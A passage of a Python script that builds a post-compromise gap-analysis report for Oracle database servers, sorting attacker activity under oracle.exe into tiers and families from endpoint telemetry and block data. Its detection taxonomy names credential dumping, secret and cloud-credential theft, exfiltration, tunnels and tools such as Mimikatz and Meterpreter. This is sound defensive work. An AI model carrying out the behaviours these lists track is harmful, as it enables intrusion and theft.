    else. A run counts as blocked the way access_runs decides it. Returns {tier: {endpoint ID: {family: {"runs": its
    unblocked runs on the server, "line": the command line with the most of them, "line_runs": how many, "lines": every
    unblocked command line of the family on the server, in full, as [(line, its unblocked runs)]}}}}. Command
    lines that ai_validate.py judged not to show their family, and runs on servers that LSP shows as blocked, are left
    out."""
    families = [f for f, t in C.TIER.items() if t in (1, 2)]
    lines, _ = access_runs(run, families)
    lsp, invalid = read_lsp_blocked(run), access_verdicts(run)
    out = {1: defaultdict(dict), 2: defaultdict(dict)}
    for (family, key), line in lines.items():
        if (family, key) in invalid:
            continue
        per_server = Counter(ep for (ep, _), rules in line["runs"].items()
                             if not rules["blocked"] and ep.replace("-", "") not in lsp)
        for ep, n in per_server.items():
            mine = out[C.TIER[family]][ep].setdefault(family, {"runs": 0, "line": "", "line_runs": 0, "lines": []})
            mine["runs"] += n
            mine["lines"].append((line["shown"], n))
            if (n, len(line["shown"])) > (mine["line_runs"], len(mine["line"])):
                mine["line"], mine["line_runs"] = line["shown"], n
    return out


def unblocked_order(tier, activity, hosts):
    """The servers with unblocked activity of this tier in the order the report lists them: customers with the MDR
    service first, then the customer with the most servers, and each customer's servers by hostname. Returns the
    endpoint IDs and the customers' servers."""
    by_customer = defaultdict(list)
    for ep in activity[tier]:
        if ep in hosts:
            by_customer[hosts[ep]["customer_id"]].append(ep)

    def mdr(cust):
        return any(hosts[ep].get("mdr") == "yes" for ep in by_customer[cust])

    order = [ep for cust in sorted(by_customer, key=lambda c: (not mdr(c), -len(by_customer[c]), c))
             for ep in sorted(by_customer[cust], key=lambda e: (hosts[e]["hostname"].lower(), e))]
    return order, by_customer


def write_unblocked_hosts(activity, all_hosts, out, pre):
    """One CSV per tier, tier1_unblocked_activity_hosts.csv and tier2_unblocked_activity_hosts.csv: the servers of the
    "Tier 1 - Unblocked Activity Hosts" and "Tier 2 - Unblocked Activity Hosts" tabs, in the same order. One row for each
    unblocked command line of a family on a server, in full (not cut), with its unblocked runs, so a server has as many
    rows as it ran unblocked lines. A row per line keeps every cell short: a spreadsheet cell holds 32,767 characters and
    a server can run hundreds of long lines."""
    hosts = {h["endpoint_id"]: h for h in all_hosts}
    for tier in (1, 2):
        order, _ = unblocked_order(tier, activity, hosts)
        with open(out / f"{pre}tier{tier}_unblocked_activity_hosts.csv", "w", encoding="utf-8", newline="") as f:
            w = csv.writer(f)
            w.writerow(["customer_id", "machine_id", "hostname", "license", "blocked", "case_created",
                        "family", "unblocked_runs", "command_line"])
            for ep in order:
                h, fams = hosts[ep], activity[tier][ep]
                for fam, d in sorted(fams.items(), key=lambda kv: (-kv[1]["runs"], kv[0])):
                    for text, n in sorted(d["lines"], key=lambda ln: (-ln[1], ln[0])):
                        w.writerow([h["customer_id"], ep.replace("-", ""), h["hostname"], "MDR" if h.get("mdr") == "yes" else "",
                                    h["blocked"], h["case_created"], fam, n, text])


def unblocked_hosts_section(tier, activity, all_hosts, start, end, servers):
    """Every intrusion-set server where activity of this tier ran without being blocked, blocked elsewhere or not. One
    row per server and family, a customer's servers together, the customer with the most servers first."""
    hosts = {h["endpoint_id"]: h for h in all_hosts}
    order, by_customer = unblocked_order(tier, activity, hosts)
    lines = ["", f"## Tier {tier} - Unblocked Activity Hosts", ""]
    if not order:
        return lines + [f"No Tier {tier} activity ran unblocked on any intrusion-set server in the window."]
    lines += [f"{len(order)} servers at {len(by_customer)} customers where Tier {tier} activity "
              f"({C.TIER_NAMES[tier].lower()}) ran and was not blocked between {start} and {end} UTC, whether or not the "
              f"server was blocked for something else. A run is one command line on one server in one minute; it is "
              f"not blocked when no block landed on that command line or on the process above it. Customers with the MDR "
              f"service come first; a customer's servers are together, the customer with the most servers first. The "
              f"details of each server, with its unblocked command lines, follow the list.", "",
              "| Customer ID | Machine ID | Hostname | License |", "|---|---|---|---|"]
    for ep in order:
        h = hosts[ep]
        lines.append(f"| `{h['customer_id']}` | `{ep.replace('-', '')}` | {h['hostname']} | {'MDR' if h.get('mdr') == 'yes' else ''} |")
    return lines + server_details([servers[e] for e in order if e in servers], lambda h: activity[tier][h["endpoint_id"]], "Unblocked activity")


# The families of "Using the access" (as command_report.py groups them), with the number of command lines each of the
# two tables below shows.
# The parts of an attack that get a pair of sections (what was blocked, what was not), in report order, as command_report.py
# groups them: a title, what it covers and its families.
ACCESS_GROUPS = [
    ("Getting in", "Getting the attacker's code onto the server and running it: downloads, payloads, command-and-control and web shell / OS command injection.",
     ["payload_download", "payload_run", "dropped_binary", "c2_beacon", "webshell_placement", "in_memory_code"]),
    ("Maintaining access", "Making sure the attacker can come back: scheduled tasks, services, Run keys, new accounts, tunnels and other ways back in.",
     ["persistence", "account_creation", "tunnel"]),
    ("Escalating privileges", "Going from the Oracle database server's limited account to full control of the server, with potato and PrintSpoofer tools and the like.",
     ["privilege_escalation_tool"]),
    ("Moving laterally", "Reaching other machines on the network from the Oracle database server: PsExec and remote services, admin shares, remote scheduled tasks, WMI, WinRM and remote desktop.",
     ["lateral_movement"]),
    ("Using the access", "What the attacker does once in: stolen credentials and secrets, data, coins and ransom.",
     ["credential_dumping", "secret_hunting", "cloud_credential_theft", "exfiltration", "cryptomining",
      "ransomware_staging", "ransomware"]),
]
ACCESS_FAMILIES = [f for _, _, families in ACCESS_GROUPS for f in families]
# Every Tier 1 and 2 family, the ones ai_validate.py checks: the sections above plus the families they do not show
# (defense evasion, killing processes), which still count in the Unblocked Activity Hosts tabs.
JUDGED_FAMILIES = ACCESS_FAMILIES + sorted(f for f, t in C.TIER.items() if t in (1, 2) and f not in ACCESS_FAMILIES)
ACCESS_LINES = 20
ACCESS_SAMPLES = 5
ACCESS_CHARS = 300


def access_runs(run, families=None):
    """Every run of a "Using the access" command line on the intrusion set, each with the rules that blocked it and the
    rules that detected it without blocking. A run is one command line on one server in one minute: a shell command and
    the process it starts are one run, and so are lines that differ only in numbers or IDs. It is blocked when a blocking
    hit landed on its process or on the nearest process above it that has one, or when Sophos detected it by name
    (CryptoGuard, a ransomware or Mimikatz detection). The Oracle database process itself does not count: a block of code inside
    the worker does not block the commands it starts. A detection is a hit from a detection rule that does not block
    (the running-process rows are telemetry, not hits).
    Returns {(family, line key): {"shown": the longest form seen, "runs": {(endpoint_id, minute): {"blocked": rules,
    "detected": rules}}}} and each server's customer, hostname and license."""
    dataset = run / "dataset"
    parent, by_time = {}, defaultdict(list)
    for d in read_csv(dataset / "descendants.csv"):
        parent[(d["endpoint_id"], d["sophos_pid"])] = d["parent_sophos_pid"]
        when = datetime.fromtimestamp(int(d["time"]), UTC).strftime("%Y-%m-%d %H:%M:%S")
        by_time[(d["endpoint_id"], d["process_name"].lower(), when)].append(d["sophos_pid"])
    # Rules by process, split into the ones that block and the detections that do not.
    by_pid = {kind: defaultdict(lambda: defaultdict(set)) for kind in ("blocked", "detected")}
    by_name = defaultdict(lambda: defaultdict(set))
    for h in read_csv(dataset / "hits.csv"):
        rule = h["detection_name"] or h["ioc_detection_id"]
        if h["monitor_mode"] == "0":
            by_pid["blocked"][h["endpoint_id"]][h["sophos_pid"]].add(rule)
            by_name[h["endpoint_id"]][h["process_name"].lower()].add(rule)
        elif h["query_name"] != "running_processes_windows_sophos":
            by_pid["detected"][h["endpoint_id"]][h["sophos_pid"]].add(rule)

    def chain_rules(kind, ep, pid):
        """The rules on a process, or if it has none, on the nearest process above it that has. The walk stops below the
        Oracle database process: the worker is not a row of the process data, so it is never reached."""
        for _ in range(10):
            if (ep, pid) not in parent:
                break
            if by_pid[kind][ep].get(pid):
                return by_pid[kind][ep][pid]
            pid = parent[(ep, pid)]
        return set()

    lines, hosts = {}, {h["endpoint_id"]: h for h in read_csv(dataset / "hosts.csv")}
    for r in read_csv(dataset / "activity.csv"):
        if r["family"] not in (families or ACCESS_FAMILIES):
            continue
        ep = r["endpoint_id"]
        named = re.match(re.escape(C.DETECTED) + r"(\S+)", r["command_line"])
        found = {"blocked": set(), "detected": set()}
        if named:
            found["blocked"] = {f"{named.group(1).rstrip(':,;')} (detection)"}
        elif (ep, r["process_name"].lower(), r["time_utc"]) in by_time:
            for pid in by_time[(ep, r["process_name"].lower(), r["time_utc"])]:
                for kind in found:
                    found[kind] |= chain_rules(kind, ep, pid)
        else:
            # CryptoGuard's rows are not in the Oracle database process rows: they come from its own hit, on the encrypting process.
            found["blocked"] = set(by_name[ep].get(r["process_name"].lower(), set()))
        key = (r["family"], C.normalise(summary_key(r["command_line"])))
        line = lines.setdefault(key, {"key": key[1], "shown": "", "runs": {}, "family": r["family"], "depths": set()})
        if r["depth"]:
            line["depths"].add(int(r["depth"]))
        if len(r["command_line"].strip()) > len(line["shown"]):
            line["shown"] = r["command_line"].strip()
        run_rules = line["runs"].setdefault((ep, minute(r["time_utc"])), {"blocked": set(), "detected": set()})
        for kind in found:
            run_rules[kind] |= found[kind]
    return lines, hosts


def rule_counts(runs, kind):
    """The rules of one kind over a set of runs, each with the number of runs it covers, most runs first."""
    by = Counter(rule for rules in runs.values() for rule in rules[kind])
    return ", ".join(f"{rule} x{n}" for rule, n in sorted(by.items(), key=lambda kv: (-kv[1], kv[0])))


def access_table(rows, blocked, hosts):
    """The two tables of one block of a family. rows: [(line, {(endpoint, minute): rules})] already limited to the runs
    of this table (blocked or not), most servers first, then most runs. The first lists the command lines, numbered;
    the second lists the sample servers of each numbered line, one server per row."""
    cols = ["#", "Command line", "Depth", "Blocked runs" if blocked else "Unblocked runs", "Servers"]
    if blocked:
        cols.append("Blocked by")
    cols.append("Detected by")
    out = ["| " + " | ".join(cols) + " |", "|" + "---|" * len(cols)]
    samples = ["", f"Sample servers of the command lines above (up to {ACCESS_SAMPLES} each, the servers with the most runs first):", "",
               "| # | Customer ID | Machine ID | Hostname | License |", "|---|---|---|---|---|"]
    for n, (line, runs) in enumerate(rows[:ACCESS_LINES], 1):
        per_server = Counter(ep for ep, _ in runs)
        shown = line["shown"] if len(line["shown"]) <= ACCESS_CHARS else line["shown"][:ACCESS_CHARS] + "..."
        # The depth under the Oracle database process (1 is a direct child); a shell command and the process it starts show two.
        depth = ", ".join(str(d) for d in sorted(line["depths"])) or "-"
        row = [str(n), cell(shown), depth, str(len(runs)), str(len(per_server))]
        if blocked:
            row.append(rule_counts(runs, "blocked"))
        row.append(rule_counts(runs, "detected"))
        out.append("| " + " | ".join(row) + " |")
        for i, ep in enumerate(sorted(per_server, key=lambda ep: (-per_server[ep], hosts[ep]["customer_id"], ep))[:ACCESS_SAMPLES]):
            h = hosts[ep]
            samples.append(f"| {n if i == 0 else ''} | `{h['customer_id']}` | `{ep.replace('-', '')}` | {h['hostname']} | "
                           f"{'MDR' if h.get('mdr') == 'yes' else ''} |")
    return out + samples


def access_split(run, families=None):
    """The command lines of every "Using the access" family, split into the runs that were blocked and the ones that
    were not. Returns [(family, [(line, runs)] blocked, [(line, runs)] not blocked)] and each server's details; the
    rows of each list are in table order (most servers first, then most runs)."""
    lines, hosts = access_runs(run, families)
    lsp = read_lsp_blocked(run)
    out = []
    for family in families or ACCESS_FAMILIES:
        mine = [l for (f, _), l in lines.items() if f == family]
        split = {True: [], False: []}
        for line in mine:
            for blocked in split:
                runs = {k: rules for k, rules in line["runs"].items()
                        if bool(rules["blocked"]) == blocked and (blocked or k[0].replace("-", "") not in lsp)}
                if runs:
                    split[blocked].append((line, runs))
        for rows in split.values():
            rows.sort(key=lambda lr: (-len({ep for ep, _ in lr[1]}), -len(lr[1]), lr[0]["shown"]))
        if mine:
            out.append((family, split[True], split[False]))
    return out, hosts


def access_verdicts(run):
    """The lines that ai_validate.py judged not to show their family, as {(family, line key): reason}; empty when the
    run has no access_validation.json."""
    path = run / "access_validation.json"
    if not path.exists():
        return {}
    return {(j["family"], j["key"]): j["reason"] for j in json.loads(path.read_text(encoding="utf-8"))["judgments"]
            if not j["valid"]}


def access_group(title, blurb, families, split, hosts, invalid, removed_file):
    """The two sections of one part of an attack (what was blocked, what was not): how to read them, a summary table of
    the families, then one block per family with its command lines. The not-blocked lines that ai_validate.py judged not
    to show their family are left out. Returns the lines and the removed lines, as (family name, line, runs, reason)."""
    blocks, removed = [], []                     # per family: (name, servers, blocked rows, not-blocked rows, lines removed)
    for family, yes, no in split:
        if family not in families:
            continue
        name = C.activity_phrase(family).title().replace("oracle.exe", "oracle.exe").replace("-And-", "-and-")
        kept = [(l, r) for l, r in no if (family, l["key"]) not in invalid]
        removed += [(name, l, r, invalid[(family, l["key"])]) for l, r in no if (family, l["key"]) in invalid]
        blocks.append((name, len({ep for _, runs in yes + kept for ep, _ in runs}), yes, kept, len(no) - len(kept)))

    runs_of = lambda rows: sum(len(runs) for _, runs in rows)
    blocks = [b for b in blocks if b[1]]
    blocks.sort(key=lambda b: (-(runs_of(b[2]) + runs_of(b[3])), b[0]))      # the family with the most runs first
    plural = lambda n, word: f"{n:,} {word}{'s' * (n != 1)}"

    def family_blocks(blocked, notes):
        """One block per family that has rows in this section, the family with the most runs first: its name, a line of
        totals and the tables."""
        out, shown = [], [b for b in blocks if (b[2] if blocked else b[3])]
        shown.sort(key=lambda b: (-runs_of(b[2] if blocked else b[3]), b[0]))
        for i, (name, n, yes, no, dropped) in enumerate(shown):
            rows = yes if blocked else no
            out += ["", "---", ""] if i else [""]
            out += [f"### {name}", "",
                    f"{plural(runs_of(rows), 'run')} of {plural(len(rows), 'command line')}"
                    + (f"; the {ACCESS_LINES} most widespread are shown." if len(rows) > ACCESS_LINES else ".")
                    + (f" {plural(dropped, 'command line')} removed for not showing this behavior (see {removed_file})."
                       if dropped and not blocked else ""), ""]
            out += access_table(rows, blocked, hosts) + [""]
        return out or ["", "None.", ""]

    out = ["", f"## {title}: what was blocked", "",
           f"{blurb} Every intrusion-set server is included, blocked or not. Each row is a command line (numbers and IDs that change between runs "
           f"count as one), most servers first, then most runs. Each table shows the top {ACCESS_LINES}.", "",
           "- **Run:** one command line on one server in one minute.",
           "- **Depth:** how far below the Oracle database process the command ran: 1 is a direct child, 2 a grandchild. A shell command and "
           "the process it starts show two depths.",
           "- **Blocked:** a blocking hit landed on the run, or on the nearest process above it (not the Oracle database process), or Sophos "
           "detected it by name. Every other run is not blocked, even on a server that was blocked for something else.",
           "- **Detected by:** rules that fired on the run without blocking it.",
           f"- **Sample servers:** up to {ACCESS_SAMPLES} per command line, under each table.", "",
           ]
    # The family table is repeated in both sections.
    summary = ["| Family | Servers | Runs | Blocked | Not blocked | Blocked share |", "|---|---|---|---|---|---|"]
    for name, n, yes, no, _ in blocks:
        b, u = runs_of(yes), runs_of(no)
        summary.append(f"| {name} | {n} | {b + u:,} | {b:,} | {u:,} | {round(100 * b / (b + u)) if b + u else 0}% |")
    out += summary
    out += family_blocks(True, "")
    out += ["", f"## {title}: what was not blocked", "",
            "The command lines that ran and were not blocked, by family. Same columns as above, without Blocked by. Command lines "
            "that Claude judged not to show their family are left out.", ""]
    out += summary
    out += family_blocks(False, "")
    return out, removed


def access_sections(run):
    """The sections of every group in ACCESS_GROUPS, and the lines taken out of them."""
    split, hosts = access_split(run, JUDGED_FAMILIES)
    invalid = access_verdicts(run)
    out, removed = [], []
    for title, blurb, families in ACCESS_GROUPS:
        lines, dropped = access_group(title, blurb, families, split, hosts, invalid, A.report_prefix(run) + "access_removed.csv")
        out += lines
        removed += dropped
    # Lines taken out for the families no section shows are listed too.
    for family, _, no in split:
        if family not in ACCESS_FAMILIES:
            removed += [(family_title(family), l, r, invalid[(family, l["key"])]) for l, r in no if (family, l["key"]) in invalid]
    return out, removed


def report(ranked, manifest, all_hosts, lsp_count, overview, rows, access, unblocked, extras, servers):
    start, end = manifest["window_start_utc"], manifest["window_end_utc"]
    hours = round((datetime.strptime(end, "%Y-%m-%d %H:%M") - datetime.strptime(start, "%Y-%m-%d %H:%M")).total_seconds() / 3600)
    exploited = len(all_hosts)
    # Blocks seen in the data lake only; the servers LSP shows as blocked are counted on their own line below.
    blocked = sum(1 for h in all_hosts if h["blocked"] == "yes") - lsp_count
    lines = ["# Oracle Post-Compromise: Gap Analysis Report", "", *overview, "## Methodology", "",
             f"- oracle.exe child processes from {start} to {end} UTC ({hours} hours) were analyzed across all regions.",
             f"- The intrusion set is every Oracle database server that had attacker activity under oracle.exe in Tier 1, 2 or 3: "
             f"{exploited:,} servers at {len({h['customer_id'] for h in all_hosts}):,} customers, of which {blocked:,} "
             f"had a blocking hit.",
             f"- Endpoints with any blocking hit (behaviour engine, AMSI, HMPA, ML, IPS, reputation) were left out. "
             f"Each endpoint is judged on its own hits. Servers with a case but "
             f"no block were kept. Blocks and cases were checked from {start} to {end} UTC.",
             *([f"- {lsp_count} more servers had a block in LSP that the data lake does not carry; they were left out "
                f"too."] if lsp_count else []),
             "- The remaining endpoints are shown below by tier.", "",
             "| Tier | Confidence | Endpoints | Customers | Endpoints with a case | Endpoints without a case |",
             "|---|---|---|---|---|---|"]
    for t, name in C.TIER_NAMES.items():
        tier = [h for h in ranked if int(h["tier"]) == t]
        with_case = sum(1 for h in tier if h["case_created"] == "yes")
        lines.append(f"| {t} | {name} | {len(tier)} | {len({h['customer_id'] for h in tier})} | {with_case} | {len(tier) - with_case} |")
    lines += ["",
              "- Every command line started under the Oracle database process is matched against evidence families, and each family "
              "belongs to one tier. A server takes the tier of its most serious family.",
              "- Tier 1, payload or impact: a downloaded payload that was run, a rare program run from a staging folder, "
              "a web shell placed, code blocked inside the Oracle database process (AmsiGuard), secret theft, cloud-metadata theft, "
              "credential dumping, a command-and-control loop, ransomware staging, ransomware (CryptoGuard caught "
              "encryption, or a ransomware program was detected), exfiltration or data staging, cryptomining, or "
              "lateral movement.",
              "- Tier 2, foothold, privesc, or evasion: persistence, new accounts, tunnels, defense evasion, killing processes or stopping services, "
              "privilege-escalation tools, or a download with no run seen. Killing processes or stopping services counts only "
              "on a server with another activity, because a customer's own software does it too.",
              "- Tier 3, probe or recon only: exploit probes, bursts of recon, internal discovery, or a rule hit with "
              "nothing more.",
              "- Detections after the Oracle compromise began on a server also count as its activities: web shell files, "
              "attack tools (potatoes, Mimikatz, Impacket, Meterpreter), ransomware programs, miners, AMSI bypasses and "
              "antivirus killers by name; generic malware only in the Oracle database process, a process it started or a program in "
              "a staging folder, counted as a download because Sophos blocked it rather than as a run; CryptoGuard catching encryption; and AmsiGuard blocking code inside the Oracle database process. "
              "They are not command lines, so the command-line tables leave them out, except CryptoGuard's, which "
              "keeps the encrypting process's command line (depth 0: not started under oracle.exe).",
              f"- A command run more than {A.PERIODIC} times on one server is treated as routine and ignored. A single "
              "recon command, or dr_persist_22a below case-creating severity, does not set a tier on its own.",
              f"- Command lines reviewed by hand and found to be the customer's own software ({len(C.BENIGN)} kinds, "
              "such as a deployment tool, a backup job or a document check) are ignored, together with any rule hit on "
              "them. A server with nothing else is not in the intrusion set."]

    lines += server_table(ranked, "no", start, end)
    lines += server_table(ranked, "yes", start, end)
    lines += ransomware_hosts(all_hosts, rows, start, end, servers)
    for t in (1, 2):
        lines += unblocked_hosts_section(t, unblocked, all_hosts, start, end, servers)
    lines += access
    return "\n".join(lines)


# --------------------------------------------------------------------------------------------------
def write_csvs(ranked, out, pre):
    def command_lines(h):
        """Each command line the server ran, once, oldest first, with every family it matched.
        Rows that describe a finding rather than a command line (see NOT_COMMANDS) are left out."""
        families = defaultdict(list)
        for r in h["rows"]:
            if not is_command(r):
                continue
            fams = families[(minute(r["time_utc"]), r["command_line"])]
            if r["family"] not in fams:
                fams.append(r["family"])
        return [f"{t} [{', '.join(fams)}] {cmd}" for (t, cmd), fams in families.items()]

    # Servers with no case first, as in the report's "Servers without a block or a case" table, each group
    # in report order.
    with open(out / f"{pre}no_block_endpoints.csv", "w", encoding="utf-8", newline="") as f:
        w = csv.writer(f)
        w.writerow(["customer_id", "machine_id", "mdr", "hostname", "tier", "case_created", "case_rules",
                    "command_line_count", "command_lines"])
        for h in sorted(ranked, key=lambda h: h["case_created"] == "yes"):
            if int(h["tier"]) in (1, 2):
                lines = command_lines(h)
                # One command line per line inside the cell.
                w.writerow([h["customer_id"], h["machine_id"], h.get("mdr", ""), h["hostname"], h["tier"], h["case_created"],
                            h["case_rules"].replace(";", "; "), len(lines), "\n".join(lines)])

    # LSP stores machine IDs without dashes.
    ids = " or ".join(f'"{h["machine_id"]}"' for h in ranked)
    (out / f"{pre}lsp_check.txt").write_text(
        f"customer.machine_id: ({ids}) and not threat.name.keyword: *!s\n", encoding="utf-8")
    # Silent detections are the ones whose threat name ends in "!s".
    (out / f"{pre}lsp_silent_check.txt").write_text(
        f"customer.machine_id: ({ids}) and threat.name.keyword: *!s\n", encoding="utf-8")


def load_validation(run, ask_claude=True):
    """Have ai_validate.py judge the not-blocked command lines of "Using the access" (a request to Claude per family)
    and write runs/<window>/access_validation.json. With ask_claude False, or when the request fails, the file from an
    earlier run is used if there is one, else no line is removed."""
    path = run / "access_validation.json"
    if ask_claude:
        print("Asking Claude to check the not-blocked command lines (ai_validate.py) ...", flush=True)
        if subprocess.run([sys.executable, str(HERE / "ai_validate.py"), str(run)]).returncode != 0:
            print("ai_validate.py failed (output above).")
    print(f"Not-blocked lines checked: {path}" if path.exists() else f"No {path.name}: no not-blocked line is removed.")


def write_removed(removed, out, pre):
    """The not-blocked lines taken out of the Using the access tables, with the reason, so they can be checked."""
    with open(out / f"{pre}access_removed.csv", "w", encoding="utf-8", newline="") as f:
        w = csv.writer(f)
        w.writerow(["family", "unblocked_runs", "servers", "reason", "command_line"])
        for name, line, runs, reason in removed:
            w.writerow([name, len(runs), len({ep for ep, _ in runs}), reason, line["shown"]])


def read_hosts(run):
    """Every intrusion-set server, how many unblocked ones LSP shows as blocked, and the servers still unblocked in
    report order with their activity rows."""
    dataset = run / "dataset"
    all_hosts = list(read_csv(dataset / "hosts.csv"))
    # Servers that LSP shows as blocked count as blocked, even when the data lake has no block for them.
    lsp_blocked = read_lsp_blocked(run)
    lsp_count = 0
    for h in all_hosts:
        if h["endpoint_id"].replace("-", "") in lsp_blocked:
            lsp_count += h["blocked"] == "no"
            h["blocked"] = "yes"
    unknown = lsp_blocked - {h["endpoint_id"].replace("-", "") for h in all_hosts}
    if lsp_blocked:
        print(f"lsp_blocked.txt: {len(lsp_blocked)} machine IDs, {lsp_count} of them unblocked servers now counted as blocked"
              + (f"; {len(unknown)} not in the intrusion set: {', '.join(sorted(unknown))}" if unknown else ""))
    print("Reading the dataset ...")
    return all_hosts, lsp_count, load(all_hosts, dataset)


def main():
    args = [a for a in sys.argv[1:] if a != "--no-ai"]
    if len(args) != 1:
        sys.exit(__doc__)
    run = Path(args[0]).resolve()
    dataset, out = run / "dataset", run / "reports"
    if not (dataset / "hosts.csv").exists():
        sys.exit(f"No dataset in {dataset}: run analyze.py for this window first.")
    out.mkdir(exist_ok=True)
    manifest = json.loads((dataset / "manifest.json").read_text(encoding="utf-8"))
    all_hosts, lsp_count, ranked = read_hosts(run)
    load_validation(run, ask_claude="--no-ai" not in sys.argv)
    access, removed = access_sections(run)
    unblocked = unblocked_activity(run)
    # Servers blocked for something else that still ran Tier 1 or 2 activity unblocked, for the Tier 1 and 2 pages.
    rows = [r for r in read_csv(dataset / "activity.csv") if r["family"] in ("ransomware", "ransomware_staging", "persistence")]
    ransomware = {r["endpoint_id"] for r in rows if r["family"] in ("ransomware", "ransomware_staging")}
    wanted = ({ep for t in (1, 2) for ep in unblocked[t]} | ransomware) - {h["endpoint_id"] for h in ranked}
    extras = load(all_hosts, run / "dataset", wanted, len(ranked) + 1)
    servers = {h["endpoint_id"]: h for h in [*ranked, *extras]}
    overview = summary(all_hosts, rows, stage_impact())
    pre = A.report_prefix(run)
    (out / f"{pre}report.md").write_text(report(ranked, manifest, all_hosts, lsp_count, overview, rows, access, unblocked, extras, servers), encoding="utf-8")
    write_csvs(ranked, out, pre)
    write_unblocked_hosts(unblocked, all_hosts, out, pre)
    write_removed(removed, out, pre)
    # Copy hunting leads (rare oracle.exe child processes) into the reports folder for easy access.
    leads_src = dataset / "hunting_leads.csv"
    if leads_src.exists():
        shutil.copy2(leads_src, out / f"{pre}hunting_leads.csv")
        print(f"Hunting leads copied to reports: {out / f'{pre}hunting_leads.csv'}")
    subprocess.run([sys.executable, str(HERE / "md_to_html.py"), str(out / f"{pre}report.md"), str(out / f"{pre}report.html")], check=True)
    tiers = Counter(int(h["tier"]) for h in ranked)
    no_case = sum(1 for h in ranked if h["case_created"] == "no")
    print(f"Unblocked servers: {len(ranked):,} (no case {no_case:,}, case {len(ranked) - no_case:,})  "
          + "  ".join(f"T{t}={tiers[t]}" for t in C.TIER_NAMES))
    print(f"Wrote the report and its CSVs to {out}")
    # The short summary of the report (summary_report.py). It is a bonus: if it fails, the report stands.
    if subprocess.run([sys.executable, str(HERE / "summary_report.py"), str(run)]).returncode != 0:
        print("summary_report.py failed (output above); the report above is complete.")


if __name__ == "__main__":
    main()
